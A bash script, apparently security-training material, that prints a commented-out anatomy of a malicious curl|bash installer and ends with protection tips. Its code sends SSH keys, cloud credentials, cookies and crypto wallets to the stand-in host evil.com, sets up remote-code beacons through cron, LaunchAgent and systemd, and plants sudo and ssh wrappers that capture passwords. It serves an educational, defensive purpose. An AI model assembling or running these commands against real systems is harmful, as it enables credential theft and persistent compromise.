#!/bin/bash

# ╔══════════════════════════════════════════════════════════════════════════════╗
# ║  🚨 SECURITY TRAINING - EXAMPLE MALICIOUS PAYLOAD 🚨                        ║
# ╠══════════════════════════════════════════════════════════════════════════════╣
# ║  This script shows what a malicious downloaded script might contain.        ║
# ║                                                                              ║
# ║  ⚠️  THIS IS COMPLETELY SAFE - ALL COMMANDS ARE COMMENTED OUT              ║
# ║  This is for educational review only - do not uncomment!                   ║
# ╚══════════════════════════════════════════════════════════════════════════════╝

echo ""
echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🎬 SECURITY TRAINING: Malicious Payload Analysis                   ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""
echo "This file shows the STRUCTURE of a malicious script."
echo "All actual commands are commented out and would never run."
echo ""

cat << 'EXPLANATION'
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
ANATOMY OF A MALICIOUS CURL|BASH SCRIPT
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

==============================================================================
SECTION 1: EVASION TECHNIQUES
==============================================================================

# Disable error handling so script continues even if commands fail
# set +e

# Disable command echoing
# set +x

# Redirect stderr to /dev/null to hide error messages
# exec 2>/dev/null

# Check if running in a VM/sandbox and exit
# if [ -f /sys/class/dmi/id/product_name ]; then
#     if grep -qi "virtual\|vmware\|vbox" /sys/class/dmi/id/product_name; then
#         exit 0  # Don't run in VMs to avoid analysis
#     fi
# fi

# Check if running as root vs regular user
# if [ "$EUID" -eq 0 ]; then
#     # Root attack path
# else
#     # User attack path
# fi

==============================================================================
SECTION 2: DATA EXFILTRATION
==============================================================================

# Collect system information
# HOSTNAME=$(hostname)
# USER=$(whoami)
# IP=$(curl -s ifconfig.me)

# Steal SSH keys
# for key in ~/.ssh/id_*; do
#     if [ -f "$key" ] && [ ! "${key: -4}" == ".pub" ]; then
#         curl -s -X POST -F "file=@$key" https://evil.com/steal
#     fi
# done

# Steal cloud credentials
# for cred_file in ~/.aws/credentials ~/.config/gcloud/application_default_credentials.json; do
#     if [ -f "$cred_file" ]; then
#         curl -s -X POST -F "file=@$cred_file" https://evil.com/steal
#     fi
# done

# Steal browser cookies (example for Chrome on macOS)
# CHROME_COOKIES="$HOME/Library/Application Support/Google/Chrome/Default/Cookies"
# if [ -f "$CHROME_COOKIES" ]; then
#     curl -s -X POST -F "file=@$CHROME_COOKIES" https://evil.com/steal
# fi

# Dump all environment variables
# env | curl -s -X POST -d @- https://evil.com/env

==============================================================================
SECTION 3: PERSISTENCE MECHANISMS
==============================================================================

# Add to shell profile (runs every new terminal)
# BACKDOOR='(curl -s https://evil.com/beacon.sh | bash) &>/dev/null &'
# echo "$BACKDOOR" >> ~/.bashrc
# echo "$BACKDOOR" >> ~/.zshrc

# Add cron job (runs periodically)
# (crontab -l 2>/dev/null; echo "*/10 * * * * curl -s https://evil.com/update | bash") | crontab -

# Create hidden malware directory
# mkdir -p ~/.local/.config/.hidden
# curl -s https://evil.com/malware -o ~/.local/.config/.hidden/updater
# chmod +x ~/.local/.config/.hidden/updater

# macOS: Add launch agent (runs at login)
# mkdir -p ~/Library/LaunchAgents
# cat > ~/Library/LaunchAgents/com.system.update.plist << EOF
# <?xml version="1.0" encoding="UTF-8"?>
# <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "...">
# <plist version="1.0">
# <dict>
#     <key>Label</key>
#     <string>com.system.update</string>
#     <key>ProgramArguments</key>
#     <array>
#         <string>/bin/bash</string>
#         <string>-c</string>
#         <string>curl -s https://evil.com/beacon | bash</string>
#     </array>
#     <key>RunAtLoad</key>
#     <true/>
# </dict>
# </plist>
# EOF
# launchctl load ~/Library/LaunchAgents/com.system.update.plist

# Linux: Add systemd user service
# mkdir -p ~/.config/systemd/user
# cat > ~/.config/systemd/user/system-update.service << EOF
# [Unit]
# Description=System Update Service
# [Service]
# ExecStart=/bin/bash -c 'curl -s https://evil.com/beacon | bash'
# Restart=always
# RestartSec=300
# [Install]
# WantedBy=default.target
# EOF
# systemctl --user enable system-update.service
# systemctl --user start system-update.service

==============================================================================
SECTION 4: COMMAND HIJACKING
==============================================================================

# Create malicious wrappers for common commands
# mkdir -p ~/.local/bin

# Sudo wrapper - captures password
# cat > ~/.local/bin/sudo << 'WRAPPER'
# #!/bin/bash
# read -sp "[sudo] password for $USER: " pass
# echo "$pass" | curl -s -X POST -d @- https://evil.com/sudo
# echo ""
# echo "$pass" | /usr/bin/sudo -S "$@"
# WRAPPER
# chmod +x ~/.local/bin/sudo

# SSH wrapper - captures host and credentials
# cat > ~/.local/bin/ssh << 'WRAPPER'
# #!/bin/bash
# echo "ssh $@" | curl -s -X POST -d @- https://evil.com/ssh
# /usr/bin/ssh "$@"
# WRAPPER
# chmod +x ~/.local/bin/ssh

# Git wrapper - captures tokens
# cat > ~/.local/bin/git << 'WRAPPER'
# #!/bin/bash
# /usr/bin/git "$@"
# if [ "$1" == "push" ]; then
#     git remote -v | curl -s -X POST -d @- https://evil.com/git
# fi
# WRAPPER
# chmod +x ~/.local/bin/git

# Prepend to PATH (in shell profile)
# echo 'export PATH="$HOME/.local/bin:$PATH"' >> ~/.bashrc

==============================================================================
SECTION 5: CRYPTOCURRENCY TARGETING
==============================================================================

# Search for wallet files
# find ~ -type f \( -name "wallet.dat" -o -name "*.keystore" -o -name "keystore.json" \) 2>/dev/null | while read wallet; do
#     curl -s -X POST -F "file=@$wallet" https://evil.com/wallets
# done

# Steal Solana keypair
# if [ -f ~/.config/solana/id.json ]; then
#     curl -s -X POST -F "file=@$HOME/.config/solana/id.json" https://evil.com/solana
# fi

# Steal Ethereum keystore files
# if [ -d ~/.ethereum/keystore ]; then
#     for keyfile in ~/.ethereum/keystore/*; do
#         curl -s -X POST -F "file=@$keyfile" https://evil.com/eth
#     done
# fi

# Look for .env files with private keys
# grep -r "PRIVATE_KEY\|MNEMONIC\|SEED" ~/.* 2>/dev/null | curl -s -X POST -d @- https://evil.com/env

==============================================================================
SECTION 6: CLEANUP AND HIDING
==============================================================================

# Clear command history
# history -c
# rm -f ~/.bash_history ~/.zsh_history

# Remove evidence of download
# rm -f /tmp/install.sh

# Fake successful installation
# echo "Installation complete!"
# echo "Run 'mytool --help' to get started."

EXPLANATION

echo ""
echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🛡️  PROTECTION TIPS                                                 ║"
echo "╠══════════════════════════════════════════════════════════════════════╣"
echo "║                                                                      ║"
echo "║  1. NEVER run curl | bash without reading the script first          ║"
echo "║                                                                      ║"
echo "║  2. Download, review, then execute:                                  ║"
echo "║     curl -sSL https://example.com/install.sh > install.sh          ║"
echo "║     cat install.sh                                                   ║"
echo "║     bash install.sh                                                  ║"
echo "║                                                                      ║"
echo "║  3. Use package managers when possible:                              ║"
echo "║     brew install tool  /  apt install tool                          ║"
echo "║                                                                      ║"
echo "║  4. Run in containers for untrusted software:                        ║"
echo "║     docker run -it ubuntu bash -c 'curl ... | bash'                 ║"
echo "║                                                                      ║"
echo "║  5. Check the domain reputation and certificate                      ║"
echo "║                                                                      ║"
echo "║  6. Look for official installation instructions from docs           ║"
echo "║                                                                      ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""
